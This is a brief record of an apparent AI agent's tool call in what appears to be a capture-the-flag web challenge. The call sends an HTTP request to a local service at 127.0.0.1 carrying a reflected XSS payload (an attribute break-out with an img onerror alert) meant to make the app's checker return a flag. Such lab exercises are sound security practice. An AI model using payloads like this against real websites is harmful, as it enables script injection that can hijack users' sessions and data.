# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用属性突破 + onerror 触发 alert('XSS')，让应用内置校验器返回 flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"identifier":"exploit_xss_flag","keyword":"FLAG","max-body-size":3000,"query":{"name":"\"\u003e\u003cimg src=x onerror=alert('XSS')\u003e"},"timeout":20,"url":"http://127.0.0.1:32970/page"},"identifier":"exploit_xss_flag"}
```

